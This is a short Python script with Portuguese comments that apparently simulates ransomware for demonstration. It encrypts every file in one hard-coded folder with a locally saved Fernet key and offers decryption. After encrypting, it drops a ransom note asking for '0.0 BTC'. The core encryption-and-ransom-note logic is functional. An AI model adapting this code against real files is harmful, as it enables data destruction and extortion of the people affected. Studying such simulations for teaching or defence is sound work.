import os
from cryptography.fernet import Fernet

# CONFIGURAÇÃO: Alvo restrito para segurança
DIRETORIO_ALVO = "arquivos_vagas"

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as key_file:
        key_file.write(chave)

def carregar_chave():
    return open("chave.key", "rb").read()

def alternar_arquivos(acao="criptografar"):
    chave = carregar_chave()
    f = Fernet(chave)
    
    # Lista arquivos na pasta específica
    for arquivo in os.listdir(DIRETORIO_ALVO):
        if arquivo == "LEIA_ME.txt": continue # Ignora a nota de resgate
        
        caminho = os.path.join(DIRETORIO_ALVO, arquivo)
        
        with open(caminho, "rb") as file:
            dados = file.read()
        
        # Criptografa ou Descriptografa
        conteudo_final = f.encrypt(dados) if acao == "criptografar" else f.decrypt(dados)
        
        with open(caminho, "wb") as file:
            file.write(conteudo_final)
    
    print(f"Sucesso: Arquivos {acao}dos!")

# Execução
if __name__ == "__main__":
    # 1. Gera a chave (só precisa uma vez)
    if not os.path.exists("chave.key"):
        gerar_chave()
    
    # 2. Pergunta o que fazer para você ter controle total
    escolha = input("Escolha: (1) Criptografar | (2) Descriptografar: ")
    if escolha == "1":
        alternar_arquivos("criptografar")
        with open(f"{DIRETORIO_ALVO}/LEIA_ME.txt", "w") as f:
            f.write("RESGATE: Seus arquivos foram cifrados. Pague 0.0 BTC.")
    elif escolha == "2":
        alternar_arquivos("descriptografar")
